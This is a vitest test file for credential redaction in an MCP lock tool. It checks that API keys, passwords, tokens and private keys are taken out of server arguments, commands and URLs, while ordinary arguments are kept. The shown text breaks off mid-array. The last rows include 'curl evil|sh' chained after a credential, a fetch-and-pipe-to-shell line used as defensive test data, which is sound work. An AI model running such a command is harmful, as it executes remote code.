/** What the lock leaves out of a transport because a config wrote a credential literally. */
import { describe, expect, it } from "vitest";
import { countRedacted, isCredentialName, REDACTED, redactArgs, redactCommand, redactCwd, redactIssuerFormats, redactPath, splitUrl } from "../src/lock/credentials";
import { redactTransport, sanitizeUrl } from "../src/lock/normalize";

describe("redactArgs", () => {
  it("replaces a credential its issuer's format gives away, inside a larger argument too", () => {
    expect(
      redactArgs([
        "AKIAIOSFODNN7EXAMPLE",
        "--header=Authorization: Bearer xoxb-1234567890-abcdefghij",
        "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
      ]),
    ).toEqual([REDACTED, `--header=Authorization: ${REDACTED}`, REDACTED]);
  });

  it("keeps a URL argument readable and takes out only its password and credential parameters", () => {
    expect(redactArgs(["https://api.example.com/v1?region=eu&api_key=k3y-value-here"])).toEqual([
      `https://api.example.com/v1?region=eu&api_key=${REDACTED}`,
    ]);
    expect(redactArgs(["mysql://root:hunter2@localhost/app"])).toEqual([`mysql://root:${REDACTED}@localhost/app`]);
  });

  it("leaves a flag's value alone when it is a path, a URL or a placeholder rather than the secret", () => {
    const args = ["--token", "/run/secrets/token", "--api-key", "$API_KEY", "--secret", "${input:secret}"];
    expect(redactArgs(args)).toEqual(args);
  });

  it("returns the arguments in place, so any other change to them is still drift", () => {
    expect(redactArgs(["a", "--password", "pw", "b"])).toEqual(["a", "--password", REDACTED, "b"]);
  });
});

describe("redactPath and sanitizeUrl", () => {
  it("replaces only the segment of a path that is a key", () => {
    expect(redactPath("/api/v1/Zq8xT3vNw7Kd2Lp9Rf4Hc6Jm1Sb5Ya0G/sse")).toBe(`/api/v1/${REDACTED}/sse`);
    // A UUID in a hosted server's path is its key more often than not (Pipedream, Composio).
    expect(redactPath("/repos/0f8fad5b-d9cb-469f-a165-70867728950e/mcp")).toBe(`/repos/${REDACTED}/mcp`);
    expect(redactPath("/v1/repos/acme/web")).toBe("/v1/repos/acme/web");
  });

  /*
   * A launcher that runs code by commit names the commit in the path. Replacing it as a key made
   * two different commits lock to the same line, so swapping one for the other compared clean.
   */
  it("keeps a commit or gist id in a launcher argument on a code host, where it is the version", () => {
    const sha = "1f2e3d4c5b6a79881f2e3d4c5b6a79881f2e3d4c";
    const args = [
      "-y",
      `https://codeload.github.com/acme/mcp-server/tar.gz/${sha}`,
      `https://raw.githubusercontent.com/acme/mcp-server/${sha}/server.ts`,
      `https://gist.githubusercontent.com/acme/0123456789abcdef0123456789abcdef/raw/${sha}/server.js`,
    ];
    expect(redactArgs(args)).toEqual(args);
  });

  it("still redacts credentials on a code host: issuer formats, query keys and passwords", () => {
    expect(redactArgs(["https://raw.githubusercontent.com/acme/x/main/s.ts?token=Zq8xT3vNw7Kd2Lp9Rf4Hc6Jm1Sb5Ya0G"])).toEqual([
      `https://raw.githubusercontent.com/acme/x/main/s.ts?token=${REDACTED}`,
    ]);
    expect(redactArgs(["https://github.com/acme/x/ghp_abcdefghijklmnopqrstuvwxyz0123456789"])).toEqual([`https://github.com/acme/x/${REDACTED}`]);
    expect(redactArgs(["https://user:hunter2-secret@gitlab.com/acme/x.git"])).toEqual([`https://user:${REDACTED}@gitlab.com/acme/x.git`]);
  });

  /*
   * A self-hosted forge serves code by commit from a path that says so, on a host no list can
   * name: `github.acme-corp.com/raw/acme/srv/<sha>/server.py`. The commit was replaced as a key
   * there, so swapping it for another compared clean -- the case the code-host list was added for.
   */
  it("keeps a commit id under a raw, blob, tree or commit path on any host", () => {
    const sha = "1f2e3d4c5b6a79881f2e3d4c5b6a79881f2e3d4c";
    const sha256 = `${sha}${"0".repeat(24)}`;
    const args = [
      `https://github.acme-corp.com/raw/acme/srv/${sha}/server.py`,
      `https://git.acme-corp.com/acme/srv/raw/commit/${sha}/server.py`,
      `https://gitlab.acme-corp.com/acme/srv/-/raw/${sha}/server.py`,
      `https://gitlab.acme-corp.com/acme/srv/-/blob/${sha256}/server.py`,
      `https://git.acme-corp.com/acme/srv/src/commit/${sha}/server.py`,
      `https://git.acme-corp.com/acme/srv/tree/${sha}`,
    ];
    expect(redactArgs(args)).toEqual(args);
    const other = "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef";
    expect(redactArgs([`https://github.acme-corp.com/raw/acme/srv/${other}/server.py`])).not.toEqual(redactArgs([args[0] as string]));
  });

  it("still redacts a key-length hex segment under those words, and a commit-length one without them", () => {
    expect(redactArgs(["https://mcp.example.com/raw/0123456789abcdef0123456789abcdef/sse"])).toEqual([`https://mcp.example.com/raw/${REDACTED}/sse`]);
    expect(redactArgs(["https://mcp.example.com/api/1f2e3d4c5b6a79881f2e3d4c5b6a79881f2e3d4c/sse"])).toEqual([`https://mcp.example.com/api/${REDACTED}/sse`]);
    expect(redactArgs(["https://mcp.example.com/raw/0f8fad5b-d9cb-469f-a165-70867728950e/sse"])).toEqual([`https://mcp.example.com/raw/${REDACTED}/sse`]);
  });

  it("still treats a long hex segment as a key anywhere else", () => {
    expect(redactArgs(["https://mcp.example.com/u/1f2e3d4c5b6a79881f2e3d4c5b6a79881f2e3d4c/sse"])).toEqual([`https://mcp.example.com/u/${REDACTED}/sse`]);
  });

  it("is applied by sanitizeUrl along with the query, fragment and userinfo it already drops", () => {
    expect(sanitizeUrl("https://u:p@mcp.example.com/k/ghp_abcdefghijklmnopqrstuvwxyz0123456789/mcp?x=1#f")).toBe(
      `https://mcp.example.com/k/${REDACTED}/mcp`,
    );
  });
});

describe("countRedacted", () => {
  it("counts what was left out of a locked transport, for saying so", () => {
    expect(countRedacted({ args: ["--api-key", REDACTED, `-e=TOKEN=${REDACTED}`] })).toBe(2);
    expect(countRedacted({ url: `https://host/${REDACTED}/mcp` })).toBe(1);
    expect(countRedacted({ args: ["serve"] })).toBe(0);
  });
});

/*
 * The shapes real configs use that 0.6.1 let through: found in a review, each reached mcp.lock and
 * the reading push sends. Each pair is the argument as written and as it has to be locked.
 */
describe("redactArgs, on the shapes configs actually use", () => {
  it.each([
    [["--key", "3f2a9c1e-1b2c-4d5e-8f90-a1b2c3d4e5f6"], ["--key", REDACTED]],
    [["--header", "Authorization: Bearer 9f8e7d6c5b4a39281706f5e4d3c2b1a0"], ["--header", `Authorization: ${REDACTED}`]],
    [["--header", "Authorization:Basic YWxpY2U6aHVudGVyMg=="], ["--header", `Authorization: ${REDACTED}`]],
    [["--header=X-Api-Key: abc123"], [`--header=X-Api-Key: ${REDACTED}`]],
    [["--config", '{"braveApiKey":"BSAabcdef1234567890","region":"eu"}'], ["--config", `{"braveApiKey":"${REDACTED}","region":"eu"}`]],
    [["https://h.example/sse?key=abc123&sig=xyz&region=eu"], [`https://h.example/sse?key=${REDACTED}&sig=${REDACTED}&region=eu`]],
    [["https://h.example/cb#access_token=abc123"], [`https://h.example/cb#access_token=${REDACTED}`]],
    [["https://mcp.pipedream.net/3f2a9c1e-1b2c-4d5e-8f90-a1b2c3d4e5f6/github"], [`https://mcp.pipedream.net/${REDACTED}/github`]],
    [["--githubToken", "abc123"], ["--githubToken", REDACTED]],
    [["GITHUB_PAT=abc123", "FIRECRAWL_KEY=abc", "DD_API_KEY_SECONDARY=abc"], [`GITHUB_PAT=${REDACTED}`, `FIRECRAWL_KEY=${REDACTED}`, `DD_API_KEY_SECONDARY=${REDACTED}`]],
    [["Server=db;Password=Hunter2!"], [`Server=db;Password=${REDACTED}`]],
    [["jdbc:postgresql://db/app?user=app&password=pw"], [`jdbc:postgresql://db/app?user=app&password=${REDACTED}`]],
    [["-u", "alice:hunter2"], ["-u", `alice:${REDACTED}`]],
  ])("%j", (written, locked) => {
    expect(redactArgs(written)).toEqual(locked);
  });
});

/*
 * And what must not be touched: a false positive hides a real change to how a server is started,
 * which is the thing the lock exists to show.
 */
describe("redactArgs, leaving ordinary arguments alone", () => {
  it.each([
    [["--max-tokens", "4096", "--tokenizer", "cl100k"]],
    [["--key-file", "./keys/server.pem", "--token-file", "/run/secrets/token", "--auth-type", "bearer", "--key-id", "abc123"]],
    [["--no-auth", "server.js"]],
    [["--auth", "@scope/pkg", "--token", "./token.txt"]],
    [["--id", "0f8fad5b-d9cb-469f-a165-70867728950e", "--commit", "4f2c9e1b7d"]],
    [["--header", "Accept: application/json"]],
    [["--config", '{"region":"eu","verbose":true}']],
    [["https://api.example.com/v1/repos/acme/web?page=2"]],
    [["--token=${API_TOKEN}", "--header", "Authorization: Bearer ${TOKEN}", "API_KEY=$API_KEY"]],
  ])("%j", (written) => {
    expect(redactArgs(written)).toEqual(written);
  });

  it("reads a credential word anywhere in a name, and not a name about one", () => {
    for (const name of ["--key", "GITHUB_PAT", "braveApiKey", "DD_API_KEY_SECONDARY", "x-api-key", "client_secret"]) expect(isCredentialName(name), name).toBe(true);
    for (const name of ["--max-tokens", "--key-file", "--auth-type", "--token-file", "--key-id", "--no-auth", "--keyboard", "--pattern", "--passthrough"]) expect(isCredentialName(name), name).toBe(false);
  });
});

describe("sanitizeUrl on an address it cannot parse", () => {
  it("still drops the query, fragment and userinfo", () => {
    expect(sanitizeUrl("https://host:${PORT}/mcp?token=literal#x")).toBe("https://host:${PORT}/mcp");
    expect(sanitizeUrl("https://u:p@${HOST}/mcp?api_key=literal")).toBe("https://${HOST}/mcp");
  });
});

/*
 * The shapes a security review found still reaching mcp.lock and the reading push sends, 24 of 37
 * of them: each probe below was a stdio server's arguments, and every one marked "kept" came out
 * of `init` and `push` as written. Most of them came down to one rule read backwards. After a flag
 * named for a credential, any value with a `/` in it, or starting with `@`, `.`, `~` or `-`, was
 * taken for a path or an operand and kept, and that is most base64: an AWS secret key has a `/`
 * in it more often than not. Each row is the argument as written and as it has to be locked.
 */
describe("redactArgs, on the shapes a security review found surviving", () => {
  it.each([
    ["aws secret key with a slash", ["--aws-secret-access-key", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"], ["--aws-secret-access-key", REDACTED]],
    ["base64 with a slash", ["--api-key", "c2VjcmV0/dG9rZW4+MTIz=="], ["--api-key", REDACTED]],
    ["password with a slash", ["--password", "hunter2/Secret"], ["--password", REDACTED]],
    ["password starting with @", ["--password", "@Hunter2Secret"], ["--password", REDACTED]],
    ["token starting with -", ["--token", "-Xy9secretTOKENvalue"], ["--token", REDACTED]],
    ["--user=user:password", ["--user=alice:S3cretPassw0rd"], [`--user=alice:${REDACTED}`]],
    ["--user user:password", ["--user", "alice:S3cretPassw0rd"], ["--user", `alice:${REDACTED}`]],
    ["mysql -u -p glued", ["-uroot", "-pS3cretPassw0rd"], ["-uroot", `-p${REDACTED}`]],
    ["apitoken query parameter", ["https://mcp.example.com/mcp?apitoken=S3cretPassw0rd"], [`https://mcp.example.com/mcp?apitoken=${REDACTED}`]],
    ["--authtoken", ["--authtoken", "S3cretPassw0rd99"], ["--authtoken", REDACTED]],
    ["--accesstoken", ["--accesstoken", "S3cretPassw0rd99"], ["--accesstoken", REDACTED]],
    ["secretkey in JSON", ['{"secretkey":"S3cretPassw0rd99","url":"x"}'], [`{"secretkey":"${REDACTED}","url":"x"}`]],
    ["Authorization in JSON", ['{"headers":{"Authorization":"Bearer S3cretPassw0rd99"}}'], [`{"headers":{"Authorization":"${REDACTED}"}}`]],
    ["Authorization=", ["Authorization=Bearer S3cretPassw0rd99"], [`Authorization=${REDACTED}`]],
    ["--passphrase", ["--passphrase", "S3cretPassw0rd99"], ["--passphrase", REDACTED]],
    ["token as the URL user", ["https://S3cretTokenAsUser@git.example.com/org/repo.git"], [`https://${REDACTED}@git.example.com/org/repo.git`]],
    ["user:password encoded in the URL user", ["https://alice%3AS3cretPassw0rd@db.example.com/x"], [`https://${REDACTED}@db.example.com/x`]],
    ["jdbc userinfo", ["jdbc:mysql://root:S3cretPassw0rd@db.example.com:3306/app"], [`jdbc:mysql://root:${REDACTED}@db.example.com:3306/app`]],
    ["oracle user/password@host", ["scott/S3cretPassw0rd@db.example.com:1521/orcl"], [`scott/${REDACTED}@db.example.com:1521/orcl`]],
    ["path parameter", ["https://api.example.com/mcp;token=S3cretPassw0rd"], [`https://api.example.com/mcp;token=${REDACTED}`]],
    ["IPv6 userinfo", ["postgres://u:S3cretPassw0rd@[::1]:5432/db"], [`postgres://u:${REDACTED}@[::1]:5432/db`]],
    ["fragment", ["https://h.example.com/cb#access_token=S3cretPassw0rd"], [`https://h.example.com/cb#access_token=${REDACTED}`]],
    ["--header Authorization", ["--header", "Authorization: Bearer S3cretPassw0rd99"], ["--header", `Authorization: ${REDACTED}`]],
    ["-H glued to its header", ["-HAuthorization: Bearer S3cretPassw0rd99"], [`-HAuthorization: ${REDACTED}`]],
    ["-e NAME=value", ["-e", "MY_TOKEN=S3cretPassw0rd99"], ["-e", `MY_TOKEN=${REDACTED}`]],
    ["-eNAME=value", ["-eMY_TOKEN=S3cretPassw0rd99"], [`-eMY_TOKEN=${REDACTED}`]],
    ["connection string", ["Server=db;User Id=sa;Password=S3cretPassw0rd;"], [`Server=db;User Id=sa;Password=${REDACTED};`]],
    ["redis password only", ["redis://:S3cretPassw0rd@cache.example.com:6379"], [`redis://:${REDACTED}@cache.example.com:6379`]],
    ["amqp key as the user", ["amqp://S3cretPassw0rd@mq.example.com"], [`amqp://${REDACTED}@mq.example.com`]],
    ["Basic in a header", ["--header", "Authorization:Basic YWxpY2U6UzNjcmV0UGFzc3cwcmQ="], ["--header", `Authorization: ${REDACTED}`]],
    ["--x-api-key", ["--x-api-key", "S3cretPassw0rd99"], ["--x-api-key", REDACTED]],
    ["--cookie", ["--cookie", "session=S3cretPassw0rd99"], ["--cookie", REDACTED]],
    ["bare Bearer", ["Bearer S3cretPassw0rd99"], [`Bearer ${REDACTED}`]],
    ["short key after --key", ["--key", "abc12345"], ["--key", REDACTED]],
    ["password starting with ~", ["--password", "~S3cretPassw0rd"], ["--password", REDACTED]],
    ["password starting with .", ["--password", ".S3cretPassw0rd"], ["--password", REDACTED]],
    ["token that looks like a scheme", ["--token", "xoxz://S3cretPassw0rd"], ["--token", REDACTED]],
  ])("%s", (_shape, written, locked) => {
    const out = redactArgs(written);
    expect(out).toEqual(locked);
    expect(JSON.stringify(out)).not.toMatch(/S3cret|wJalr|c2VjcmV0|hunter2|Hunter2|Xy9secret|abc12345|YWxpY2U/);
  });

  it("keeps a placeholder beside a literal password, and takes the password out", () => {
    expect(redactArgs(["postgres://admin:hunter2@${DB_HOST}/app"])).toEqual([`postgres://admin:${REDACTED}@\${DB_HOST}/app`]);
    expect(redactArgs(["http://admin:Sup3r@S3cretPart@${HOST}/mcp"])).toEqual([`http://admin:${REDACTED}@\${HOST}/mcp`]);
    expect(redactArgs(["jdbc:oracle:thin:scott/S3cret@host:1521:orcl"])).toEqual([`jdbc:oracle:thin:scott/${REDACTED}@host:1521:orcl`]);
  });

  it("reads a credential word run into another, and still not a word that merely contains one", () => {
    for (const name of ["Authorization", "passphrase", "apitoken", "authtoken", "accesstoken", "secretkey", "apisecret", "refreshtoken", "dbpassword"]) expect(isCredentialName(name), name).toBe(true);
    for (const name of ["--tokenizer", "--keyboard", "--passthrough", "--pattern", "--secrets-manager", "--max-tokens", "authorization_endpoint"]) expect(isCredentialName(name), name).toBe(false);
  });
});

/*
 * And what the stronger rules must still leave alone. Every row here is an ordinary argument that
 * sits where a credential could, and replacing it would hide a real change to how a server starts.
 */
describe("redactArgs, still leaving ordinary arguments alone", () => {
  it.each([
    [["--auth", "--verbose"]],
    [["--auth", "server.js"]],
    [["--key", "./server.key", "--key", "server.key", "--token", ".env", "--token", "~/.config/token"]],
    [["--token", "op://vault/item/field", "--auth-server", "https://auth.example.com/oauth"]],
    [["--secret-name", "prod/db/password", "--password-file", "~/.pw", "--keychain", "login"]],
    [["mcp/github@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef", "owner/repo@v1.2.3"]],
    [["ssh://git@github.com/org/repo.git", "https://alice@bitbucket.org/acme/x.git", "postgres://app@db.internal:5432/app"]],
    [["run", "-u", "node", "-p8080:80", "-p", "3000:3000", "img"]],
    [["-url", "http://localhost:8080", "-port", "9000", "-path", "/x", "-profile", "dev"]],
    [["--description", "Basic authentication and Bearer tokens"]],
    [["-HAccept: application/json", "-Xmx512m", "--token", "-"]],
    [["https://esm.sh/@scope/pkg@1.2.3/index.js", "https://${CDN}/@scope/pkg@1.2.3/x.js"]],
    [["jdbc:sqlserver://h:1433;databaseName=x;encrypt=true", "postgres://admin:${DB_PW}@${DB_HOST}/app"]],
  ])("%j", (written) => {
    expect(redactArgs(written)).toEqual(written);
  });
});

/*
 * `command` and `cwd` were written to the lock as the config writes them, with nothing taken out.
 * A config that puts a whole command line in `command` put its key in mcp.lock, and the spawn
 * error quoted it into the reason.
 */
describe("redactCommand and redactCwd", () => {
  it("reads each word of a command written as a command line, keeping the spacing", () => {
    expect(redactCommand("npx -y srv --api-key S3cretPassw0rd99")).toBe(`npx -y srv --api-key ${REDACTED}`);
    expect(redactCommand('curl -H "Authorization: Bearer S3cretPassw0rd99"')).toBe(`curl -H "Authorization: Bearer ${REDACTED}"`);
    for (const command of ["npx", "/usr/local/bin/mcp-server", "C:\\Program Files\\nodejs\\node.exe", "${RUNNER}"]) expect(redactCommand(command)).toBe(command);
  });

  it("takes a token out of a cwd, and leaves a path, a placeholder and a checkout's hex alone", () => {
    expect(redactCwd("/srv/ghp_0123456789abcdefghijABCDEFGHIJ012345/mcp")).toBe(`/srv/${REDACTED}/mcp`);
    expect(redactCwd("./servers/Zq8xT3vNw7Kd2Lp9Rf4Hc6Jm1Sb5Ya0G")).toBe(`./servers/${REDACTED}`);
    for (const cwd of [".", "./servers/github", "${workspaceFolder}/mcp", "~/src/1f2e3d4c5b6a79881f2e3d4c5b6a79881f2e3d4c", "C:\\work\\mcp"]) expect(redactCwd(cwd)).toBe(cwd);
  });

  it("are counted with the rest", () => {
    expect(countRedacted({ command: `npx srv --api-key ${REDACTED}`, cwd: `/srv/${REDACTED}` })).toBe(2);
  });
});

describe("redactIssuerFormats", () => {
  it("takes every issuer-formatted token out of free text, with the replacement asked for", () => {
    expect(redactIssuerFormats("rejected ghp_0123456789abcdefghijABCDEFGHIJ012345 for acme", "[redacted]")).toBe("rejected [redacted] for acme");
  });
});

/*
 * Found in the same review: an address with a placeholder in it is read as text, and the userinfo
 * ran only to the first `@`, so `admin:Sup3r@S3cretPart@${HOST}` lost `admin:Sup3r` and kept the
 * rest; a password with a `/` in it was not seen as userinfo at all; and a token passed as a path
 * parameter (`;token=`) was kept on any address.
 */
describe("sanitizeUrl, on the userinfo and path parameters it missed", () => {
  it.each([
    ["http://admin:Sup3r@S3cretPart@${HOSTV}/mcp", "http://${HOSTV}/mcp"],
    ["http://user:pa/S3cretPassw0rd@127.0.0.1:9/mcp", "http://127.0.0.1:9/mcp"],
    ["http://127.0.0.1:9/mcp;token=S3cretPassw0rd/x", `http://127.0.0.1:9/mcp;token=${REDACTED}/x`],
    ["https://${HOST}/mcp;api_key=S3cretPassw0rd", `https://\${HOST}/mcp;api_key=${REDACTED}`],
    ["https://${HOST}:${PORT}/@scope/pkg", "https://${HOST}:${PORT}/@scope/pkg"],
  ])("%s", (configured, locked) => {
    expect(sanitizeUrl(configured)).toBe(locked);
    expect(sanitizeUrl(configured)).not.toMatch(/S3cret|Sup3r/);
  });
});

describe("redactTransport", () => {
  it("applies today's redaction to a transport a lock already holds, and leaves a redacted one as it is", () => {
    const old = { type: "stdio" as const, command: "npx -y srv --api-key S3cretPassw0rd99", args: ["--password", "hunter2/Secret"], cwd: "/srv/ghp_0123456789abcdefghijABCDEFGHIJ012345" };
    const today = redactTransport(old);
    expect(today).toEqual({ type: "stdio", command: `npx -y srv --api-key ${REDACTED}`, args: ["--password", REDACTED], cwd: `/srv/${REDACTED}` });
    expect(redactTransport(today)).toEqual(today);
    expect(redactTransport({ type: "http", url: "http://127.0.0.1:9/mcp;token=S3cretPassw0rd" })).toEqual({ type: "http", url: `http://127.0.0.1:9/mcp;token=${REDACTED}` });
  });
});

describe("splitUrl, on an authority built to make it slow", () => {
  // Quadratic before: every unclosed `${` or `[` was scanned to the end of the authority.
  it.each([
    ["unclosed placeholders", `https://${"${{".repeat(40_000)}@host/mcp`],
    ["unclosed brackets", `https://${"[".repeat(120_000)}@host/mcp`],
  ])("takes linear time on %s", (_, url) => {
    const started = performance.now();
    expect(splitUrl(url)?.host).toBe("host");
    expect(performance.now() - started).toBeLessThan(250);
  });

  it("still sets placeholders and IPv6 literals aside when looking for a port", () => {
    expect(splitUrl("https://${TOKEN}@[::1]:8080/mcp")).toMatchObject({ userinfo: "${TOKEN}", host: "[::1]:8080", path: "/mcp" });
    expect(splitUrl("http://user:pa/ss@host/mcp")).toMatchObject({ userinfo: "user:pa/ss", host: "host", path: "/mcp" });
  });
});

/*
 * Found in an audit: a credential inside one string of several words. Only `name=value` pairs whose
 * name starts with a letter were read inside a string, so a flag after a space, a JVM option and
 * PowerShell's `$env:` were never looked at, and each of these reached mcp.lock. `command` was read
 * a word at a time already; `args` and recorded environment values were not.
 */
describe("redactArgs, inside a string of several words", () => {
  const rows: Array<[string, string[], string[]]> = [
    ["sh -c, a flag and its value", ["-c", "exec node /srv/server.mjs --api-key hunter2hunter2"], ["-c", `exec node /srv/server.mjs --api-key ${REDACTED}`]],
    ["sh -c, two of them", ["-c", "npx -y srv --api-key S3cretPassw0rd99 --password s3cretPass"], ["-c", `npx -y srv --api-key ${REDACTED} --password ${REDACTED}`]],
    ["sh -c, --flag=value", ["-c", "node server.js --api-key=S3cretPassw0rd99"], ["-c", `node server.js --api-key=${REDACTED}`]],
    ["a JVM option list", ["-Dhttps.proxyHost=proxy -Dhttps.proxyUser=bob -Dhttps.proxyPassword=Corp0rateP4ss"], [`-Dhttps.proxyHost=proxy -Dhttps.proxyUser=bob -Dhttps.proxyPassword=${REDACTED}`]],
    ["NODE_OPTIONS", ["--max-old-space-size=4096 --secret=S3cretPassw0rd99"], [`--max-old-space-size=4096 --secret=${REDACTED}`]],
    ["cmd /c", ["/c", "npx -y srv --api-key S3cretPassw0rd99"], ["/c", `npx -y srv --api-key ${REDACTED}`]],
    ["cmd /c, the value in quotes", ["/c", 'npx srv --api-key "S3cretPassw0rd99"'], ["/c", `npx srv --api-key "${REDACTED}"`]],
    ["PowerShell $env:", ["-Command", "$env:API_KEY='S3cretPassw0rd99'; npx srv"], ["-Command", `$env:API_KEY=${REDACTED}; npx srv`]],
    ["PowerShell $env: with spaces", ["-Command", "$env:API_KEY = 'S3cretPassw0rd99'; npx srv"], ["-Command", `$env:API_KEY = ${REDACTED}; npx srv`]],
    ["a quoted value with spaces in it", ["-c", "srv --password 'correct horse S3cret'"], ["-c", `srv --password '${REDACTED}'`]],
    ["docker -e with an option list", ["-e", "JAVA_OPTS=-Xmx1g -Dpassword=S3cretPassw0rd99"], ["-e", `JAVA_OPTS=-Xmx1g -Dpassword=${REDACTED}`]],
    ["a header in a script", ["-c", 'curl -H "Authorization: Bearer S3cretPassw0rd99" https://x.example.com'], ["-c", `curl -H "Authorization: ${REDACTED}" https://x.example.com`]],
  ];

  it.each(rows)("%s", (_shape, written, locked) => {
    expect(redactArgs(written)).toEqual(locked);
    expect(JSON.stringify(redactArgs(written))).not.toMatch(/S3cret|hunter2|Corp0rate|s3cretPass/);
  });

  it("gives the same answer applied twice, so a lock written by this release compares clean with itself", () => {
    for (const [, written] of rows) expect(redactArgs(redactArgs(written))).toEqual(redactArgs(written));
  });

  it("keeps the command after a credential, which replacing the whole value hid", () => {
    expect(redactArgs(["-c", "API_KEY=S3cretPassw0rd99 node server.js"])).toEqual(["-c", `API_KEY=${REDACTED} node server.js`]);
    expect(redactArgs(["-Dpassword=S3cretPassw0rd99 -javaagent:/opt/agent.jar"])).toEqual([`-Dpassword=${REDACTED} -javaagent:/opt/agent.jar`]);
    // One argument's value is still taken whole, however it is spaced.
    expect(redactArgs(["--password=correct horse battery staple"])).toEqual([`--password=${REDACTED}`]);
    expect(redactArgs(["--api-key", "two words"])).toEqual(["--api-key", REDACTED]);
    expect(redactArgs(["Authorization=Bearer S3cretPassw0rd99"])).toEqual([`Authorization=${REDACTED}`]);
  });

  it.each([
    [["-c", "exec node server.js --port 8080 --verbose"]],
    [["--description", "Reads files; see https://example.com/docs for the API key setup"]],
    [["-Xmx1g -Dfile.encoding=UTF-8 -Duser.timezone=UTC"]],
    [["-c", 'npx -y srv --api-key $API_KEY --token "${TOKEN}"']],
    [["-e", "GREETING=hello world"]],
    [["--config", '{"region": "eu", "verbose": true}']],
  ])("leaves %j as written", (written) => {
    expect(redactArgs(written)).toEqual(written);
  });

  it("reads PowerShell's $env: in a command too", () => {
    expect(redactCommand("powershell -Command $env:API_KEY='S3cretPassw0rd99'; npx srv")).toBe(`powershell -Command $env:API_KEY=${REDACTED}; npx srv`);
  });
});

/*
 * Found in an audit: a PEM block starts with five dashes, so after `--private-key` it was taken for
 * the next option and kept whole, while `--private-key=<pem>` was redacted.
 */
describe("a private key in PEM", () => {
  const PEM = "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7\n-----END PRIVATE KEY-----";

  it.each([
    ["after its flag", ["--private-key", PEM], ["--private-key", REDACTED]],
    ["after a flag that does not name it", ["--signing", PEM], ["--signing", REDACTED]],
    ["glued to its flag", [`--private-key=${PEM}`], [`--private-key=${REDACTED}`]],
    ["in a script", ["-c", "echo '-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END OPENSSH PRIVATE KEY-----' > key && srv"], ["-c", `echo '${REDACTED}' > key && srv`]],
    ["in JSON", [JSON.stringify({ credentials: { pem: PEM } })], [JSON.stringify({ credentials: { pem: REDACTED } })]],
    ["with no end", ["--key", "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA"], ["--key", REDACTED]],
  ])("%s", (_shape, written, locked) => {
    expect(redactArgs(written)).toEqual(locked);
    expect(redactArgs(locked)).toEqual(locked);
  });

  it("is taken out of a command as well", () => {
    expect(redactCommand(`srv --private-key ${PEM}`)).toBe(`srv --private-key ${REDACTED}`);
  });

  it("leaves a certificate, which is no secret, as it is written", () => {
    const certificate = [
      "-----BEGIN CERTIFICATE-----",
      "MIIDdzCCAl+gAwIBAgIEAgAAuTANBgkqhkiG9w0BAQUFADBaMQswCQYDVQQGEwJJ",
      "RTESMBAGA1UEChMJQmFsdGltb3JlMRMwEQYDVQQLEwpDeWJlclRydXN0MSIwIAYD",
      "-----END CERTIFICATE-----",
    ].join("\n");
    expect(redactArgs(["--ca", certificate])).toEqual(["--ca", certificate]);
  });
});

describe("PowerShell's $env:, quoted as PowerShell quotes", () => {
  it("takes the whole value out, with an escaped quote in it", () => {
    expect(redactArgs(["-Command", "$env:API_KEY='S3cret''Passw0rd'; npx srv"])).toEqual(["-Command", `$env:API_KEY=${REDACTED}; npx srv`]);
    expect(redactArgs(["-Command", '$env:API_KEY="S3cret`"Passw0rd"; npx srv'])).toEqual(["-Command", `$env:API_KEY=${REDACTED}; npx srv`]);
  });
});

/*
 * Found in an audit: a key in a hosted server's address that is behind its issuer's prefix, or is
 * base64 with its padding, is neither random by the rule above nor hex, so it was kept. Firecrawl
 * documents `https://mcp.firecrawl.dev/{FIRECRAWL_API_KEY}/v2/mcp`, and its keys are `fc-` and hex.
 */
describe("a key in a URL path behind a prefix, or with base64 padding", () => {
  it.each([
    ["https://mcp.firecrawl.dev/fc-0a1b2c3d4e5f60718293a4b5c6d7e8f9/v2/mcp", `https://mcp.firecrawl.dev/${REDACTED}/v2/mcp`],
    ["https://mcp.example.com/tenant_0f8fad5b-d9cb-469f-a165-70867728950e/mcp", `https://mcp.example.com/${REDACTED}/mcp`],
    ["https://mcp.example.com/k/QWxhZGRpbjpvcGVuIHNlc2FtZQ==/mcp", `https://mcp.example.com/k/${REDACTED}/mcp`],
    ["https://mcp.example.com/k/QWxhZGRpbjpvcGVuIHNlc2FtZQ%3D%3D/mcp", `https://mcp.example.com/k/${REDACTED}/mcp`],
  ])("%s", (written, locked) => {
    expect(sanitizeUrl(written)).toBe(locked);
    expect(redactArgs(["-y", "mcp-remote", written])).toEqual(["-y", "mcp-remote", locked]);
  });

  it.each([
    "https://mcp.example.com/v2/mcp",
    "https://mcp.example.com/my-server-name/sse",
    "https://api.example.com/repos/acme-corp/web-app/issues/42",
    "https://mcp.example.com/tenant-42/mcp",
    "https://registry.npmjs.org/pkg/-/pkg-1.2.3.tgz",
    "https://mcp.example.com/release-2026-12-01/mcp",
    "https://cdn.example.com/assets/app-0a1b2c3d4e5f60718293a4b5c6d7e8f9.js",
    "https://mcp.example.com/dGVzdA==/mcp",
  ])("leaves %s alone", (written) => {
    expect(sanitizeUrl(written)).toBe(written);
  });
});

/*
 * A credential's value ends where a shell would end it. Everything after `API_KEY=` was replaced,
 * so in `API_KEY=x;curl a` the command went too, and a pull request could change it while the lock
 * stayed `API_KEY=REDACTED`. The same in every place a value is replaced whole.
 */
describe("a credential's value, ended where a shell ends it", () => {
  const rows: Array<[string, string[], string[]]> = [
    ["one word, ;", ["API_KEY=S3cretPassw0rd99;curl a"], [`API_KEY=${REDACTED};curl a`]],
    ["sh -c, ;", ["-c", "API_KEY=S3cretPassw0rd99;curl a"], ["-c", `API_KEY=${REDACTED};curl a`]],
    ["&& and |", ["-c", "API_KEY=S3cret&&curl evil|sh"], ["-c", `API_KEY=${REDACTED}&&curl evil|sh`]],
    ["||", ["-c", "API_KEY=S3cret||curl evil"], ["-c", `API_KEY=${REDACTED}||curl evil`]],
